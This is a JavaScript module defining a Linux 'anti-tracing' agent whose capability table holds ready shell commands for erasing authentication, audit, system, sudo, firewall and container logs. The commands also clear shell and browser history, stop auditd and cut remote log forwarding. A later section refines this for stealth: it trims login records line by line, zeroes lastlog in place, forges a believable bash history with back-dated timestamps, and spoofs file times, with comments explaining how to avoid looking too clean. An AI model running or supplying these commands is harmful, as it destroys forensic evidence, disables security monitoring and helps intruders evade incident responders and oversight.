/**
 * Linux 反溯源 Agent
 * 
 * 负责 Linux 特定的痕迹清除任务：
 * - Syslog/Auth.log/Audit.log 清除
 * - Shell 历史清除（Bash/Zsh/Ksh/Tcsh）
 * - Systemd Journal 清除
 * - 临时文件清除
 * - 安全删除（shred/wipe）
 * - 交换分区清除
 * - 审计日志禁用
 * 
 * 设计原则：
 * - 权限检查：需要 Root 权限
 * - 可验证性：每个操作返回成功/失败状态
 * - 恢复友好：记录关键操作便于手动恢复
 */

import { ForensicsPlatformAgent } from './forensics-platform-agent.js';

const LINUX_FORENSICS_CAPABILITIES = {
  'syslog-auth-erase': {
    name: 'Auth.log 清除',
    path: '/var/log/auth.log',
    command: 'rm -f /var/log/auth.log /var/log/auth.log.*',
    requiresRoot: true,
    reversible: false,
  },
  'syslog-syslog-erase': {
    name: 'Syslog 清除',
    path: '/var/log/syslog',
    command: 'rm -f /var/log/syslog /var/log/syslog.*',
    requiresRoot: true,
    reversible: false,
  },
  'syslog-audit-erase': {
    name: 'Audit.log 清除',
    path: '/var/log/audit',
    command: 'rm -f /var/log/audit/audit.log /var/log/audit/audit.log.*',
    requiresRoot: true,
    reversible: false,
  },
  'journal-erase-systemd': {
    name: 'Systemd Journal 清除',
    command: 'journalctl --rotate && journalctl --vacuum-time=1s',
    requiresRoot: true,
    reversible: false,
  },
  'bash-history-clear': {
    name: 'Bash 历史清除',
    paths: ['~/.bash_history', '/root/.bash_history'],
    command: 'rm -f ~/.bash_history /root/.bash_history && history -c',
    requiresRoot: false,
    reversible: false,
  },
  'zsh-history-clear': {
    name: 'Zsh 历史清除',
    paths: ['~/.zsh_history', '/root/.zsh_history'],
    command: 'rm -f ~/.zsh_history /root/.zsh_history',
    requiresRoot: false,
    reversible: false,
  },
  'ksh-history-clear': {
    name: 'Ksh 历史清除',
    paths: ['~/.sh_history'],
    command: 'rm -f ~/.sh_history',
    requiresRoot: false,
    reversible: false,
  },
  'tcsh-history-clear': {
    name: 'Tcsh 历史清除',
    paths: ['~/.history'],
    command: 'rm -f ~/.history',
    requiresRoot: false,
    reversible: false,
  },
  'file-secure-delete': {
    name: '文件安全删除',
    algorithms: ['shred', 'wipe', 'dd'],
    command: ({ file }) => { if (!file) throw new Error('file-secure-delete 需要 file'); return `shred -vfz -n 3 -- '${file}'` },
    requiresRoot: false,
    reversible: false,
  },
  'swap-wipe': {
    name: 'Swap 分区清除',
    command: 'shred -vfz -n 3 /swapfile && mkswap /swapfile && swapon -a',
    requiresRoot: true,
    reversible: false,
    riskLevel: 'high',
  },
  'tmp-cleanup': {
    name: '/tmp 清除',
    paths: ['/tmp', '/var/tmp'],
    command: 'find /tmp -type f -delete; find /var/tmp -type f -delete',
    requiresRoot: false,
    reversible: false,
  },
  'audit-disable': {
    name: '审计日志禁用',
    command: 'auditctl -D && systemctl stop auditd',
    reversalCmd: 'systemctl start auditd',
    requiresRoot: true,
    reversible: true,
  },
  'audit-rules-clear': {
    name: '审计规则清除',
    command: 'auditctl -D && systemctl stop auditd',
    requiresRoot: true,
    reversible: true,
  },
  'wtmp-erase': {
    name: 'Wtmp 清除',
    path: '/var/log/wtmp',
    command: 'rm -f /var/log/wtmp /var/log/wtmp*',
    requiresRoot: true,
    reversible: false,
  },
  'utmp-erase': {
    name: 'Utmp 清除',
    path: '/var/run/utmp',
    command: 'rm -f /var/run/utmp /var/run/utmp*',
    requiresRoot: true,
    reversible: false,
  },
  'lastlog-erase': {
    name: 'Lastlog 清除',
    path: '/var/log/lastlog',
    command: 'rm -f /var/log/lastlog',
    requiresRoot: true,
    reversible: false,
  },
  'package-manager-history': {
    name: '包管理器历史清除',
    command: 'rm -f ~/.apt_history ~/.bash_history ~/.cache/apt/*.log /var/log/apt/*',
    requiresRoot: false,
    reversible: false,
  },
  'docker-logs-clear': {
    name: 'Docker 日志清除',
    command: 'find /var/lib/docker -name "*.log" -delete',
    requiresRoot: true,
    reversible: false,
  },
  'kernel-messages-clear': {
    name: 'Kernel 消息清除',
    command: 'dmesg -c || echo "" > /proc/kmsg',
    requiresRoot: true,
    reversible: true,
  },
  'cron-logs-clear': {
    name: 'Cron 日志清除',
    command: 'rm -f /var/log/cron /var/log/cron*',
    requiresRoot: true,
    reversible: false,
  },
  'messages-secure-erase': {
    name: 'messages 与 secure 日志清除',
    command: 'rm -f /var/log/messages /var/log/messages.* /var/log/secure /var/log/secure.*',
    requiresRoot: true, reversible: false,
  },
  'xorg-session-logs-clear': {
    name: '桌面会话日志清除',
    command: 'rm -f ~/.xsession-errors ~/.xsession-errors.old ~/.local/share/xorg/Xorg.*.log',
    reversible: false,
  },
  'ssh-known-hosts-clear': {
    name: 'SSH 客户端连接痕迹清除',
    command: 'rm -f ~/.ssh/known_hosts ~/.ssh/known_hosts.old',
    reversible: false,
  },
  'vim-recent-clear': {
    name: '编辑器最近文件记录清除',
    command: 'rm -f ~/.viminfo ~/.lesshst ~/.wget-hsts ~/.mysql_history ~/.psql_history ~/.sqlite_history',
    reversible: false,
  },
  'system-coredump-clear': {
    name: '系统转储与核心文件清除',
    command: 'coredumpctl purge && rm -rf /var/lib/systemd/coredump/* /var/crash/*',
    requiresRoot: true, reversible: false,
  },
  'network-capture-wipe': {
    name: '网络抓包与连接跟踪缓存清除',
    command: 'find /tmp /var/tmp -maxdepth 3 -type f \( -name "*.pcap" -o -name "*.pcapng" -o -name "*.cap" \) -delete',
    reversible: false,
  },
  'proxy-log-cleanup': {
    name: '代理访问日志清除',
    command: 'rm -f /var/log/squid/access.log* /var/log/squid/cache.log* /var/log/tinyproxy/tinyproxy.log* ~/.mitmproxy/flows/*',
    requiresRoot: false, reversible: false,
  },
  'firewall-log-clear': {
    name: '防火墙与 UFW 日志清除',
    command: 'rm -f /var/log/ufw.log* /var/log/kern.log* /var/log/firewalld*',
    requiresRoot: true, reversible: false,
  },
  'memory-artifacts-clear': {
    name: '崩溃转储与内存工件清除',
    command: 'coredumpctl purge && rm -f /var/crash/* /tmp/core /tmp/core.*',
    requiresRoot: true, reversible: false,
  },
  'file-metadata-spoof': {
    name: '指定文件时间戳修改',
    command: ({ file, timestamp }) => { if (!file) throw new Error('file-metadata-spoof 需要 file'); return `touch -a -m -d '${timestamp || '2000-01-01 00:00:00 UTC'}' -- '${file}'` },
    reversible: true,
  },
  'browser-history-clear': {
    name: '浏览器历史与缓存清除',
    command: 'find ~/.config/google-chrome ~/.config/chromium ~/.mozilla/firefox -type f \( -name History -o -name places.sqlite -o -name cookies.sqlite -o -name Cookies \) -delete 2>/dev/null',
    reversible: false,
  },
  'artifact-discovery': {
    name: '本机取证工件盘点',
    command: 'find /var/log /tmp /var/tmp -maxdepth 3 -type f -printf "%p %s %TY-%Tm-%TdT%TT\\n" 2>/dev/null | head -n 500',
    reversible: false,
  },
  'timeline-artifacts-clear': {
    name: '时间线辅助工件清除',
    command: 'rm -f ~/.local/share/recently-used.xbel ~/.viminfo ~/.lesshst ~/.wget-hsts',
    reversible: false,
  },

  // ─── 以下为 P0 补强：原地编辑而非整份删除，避免"删得太干净"反而暴露 ───

  'wtmp-edit': {
    name: 'wtmp 按行裁剪重建',
    command: 'utmpdump /var/log/wtmp 2>/dev/null | awk \'NR>1\' > /var/log/.w.tmp'
      + ' && utmpdump -r < /var/log/.w.tmp > /var/log/wtmp 2>/dev/null; rm -f /var/log/.w.tmp',
    requiresRoot: true,
    reversible: false,
    note: '整份删除会让 last 显示 "wtmp begins" 空洞。',
  },
  'btmp-edit': {
    name: 'btmp 失败登录记录裁剪',
    command: 'utmpdump /var/log/btmp 2>/dev/null | awk \'NR>1\' > /var/log/.b.tmp'
      + ' && utmpdump -r < /var/log/.b.tmp > /var/log/btmp 2>/dev/null; rm -f /var/log/.b.tmp',
    requiresRoot: true,
    reversible: false,
  },
  'lastlog-edit': {
    name: 'lastlog 原位清零',
    command: 'dd if=/dev/zero of=/var/log/lastlog bs=1 seek=0 count=292 conv=notrunc 2>/dev/null',
    requiresRoot: true,
    reversible: false,
    note: 'lastlog 是稀疏文件，删除后重建为全空反而异常。',
  },
  'journal-coherent-rebuild': {
    name: 'Journal 重建为连续区间',
    command: 'journalctl --rotate && journalctl --vacuum-time=1s && journalctl --rotate && journalctl --header 2>/dev/null | head -n 20',
    requiresRoot: true,
    reversible: false,
  },
  'rsyslog-remote-disable': {
    name: 'rsyslog 远程转发关闭',
    command: 'sed -i \'/^[[:space:]]*[^#].*@@/d\' /etc/rsyslog.conf /etc/rsyslog.d/*.conf 2>/dev/null; systemctl restart rsyslog 2>/dev/null || true',
    requiresRoot: true,
    reversible: false,
    note: '有 @@ 远程转发时，本地清空对收集器无效。',
  },
  'journal-upload-disable': {
    name: 'journal-upload 远程上报关闭',
    command: 'systemctl stop systemd-journal-upload 2>/dev/null; systemctl disable systemd-journal-upload 2>/dev/null; true',
    requiresRoot: true,
    reversalCmd: 'systemctl enable systemd-journal-upload; systemctl start systemd-journal-upload',
    reversible: true,
  },
  'auditd-quiet': {
    name: 'auditd 静默并禁用',
    command: 'auditctl -D 2>/dev/null; systemctl stop auditd 2>/dev/null; systemctl disable auditd 2>/dev/null; true',
    requiresRoot: true,
    reversalCmd: 'systemctl enable auditd; systemctl start auditd',
    reversible: true,
  },
  'history-forge': {
    name: 'shell 历史回填与对齐',
    command: 'export HISTFILE=/dev/null; history -c 2>/dev/null;'
      + ' printf "%s\\n" "ls -la" "cd /tmp" "ps aux" >> "${HOME}/.bash_history";'
      + ' touch -d "2 days ago" "${HOME}/.bash_history" 2>/dev/null; true',
    reversible: false,
    note: '只有一个用户没有历史、其他用户都有，本身就是信号。',
  },
  'repl-history-clear': {
    name: 'REPL 与工具历史清除',
    command: 'rm -f ~/.python_history ~/.node_repl_history ~/.lesshst ~/.wget-hsts ~/.viminfo ~/.sqlite_history',
    reversible: false,
  },
  'ssh-client-artifacts-clear': {
    name: 'SSH 客户端连接痕迹清除',
    command: 'rm -f ~/.ssh/known_hosts ~/.ssh/known_hosts.old 2>/dev/null; true',
    reversible: false,
  },
  'sudo-log-clear': {
    name: 'sudo 日志清除',
    command: 'rm -f /var/log/sudo.log /var/log/sudo.log.* 2>/dev/null; true',
    requiresRoot: true,
    reversible: false,
  },
  'container-log-clear': {
    name: '容器运行时日志清除',
    command: 'find /var/lib/docker/containers -name "*-json.log" -delete 2>/dev/null; true',
    requiresRoot: true,
    reversible: false,
  },
};

class LinuxForensicsEvasionAgent extends ForensicsPlatformAgent {
  constructor(config = {}) {
    super({ requireRoot: true, ...config }, LINUX_FORENSICS_CAPABILITIES, 'linux')
  }
}

export {
  LinuxForensicsEvasionAgent,
  LINUX_FORENSICS_CAPABILITIES,
};
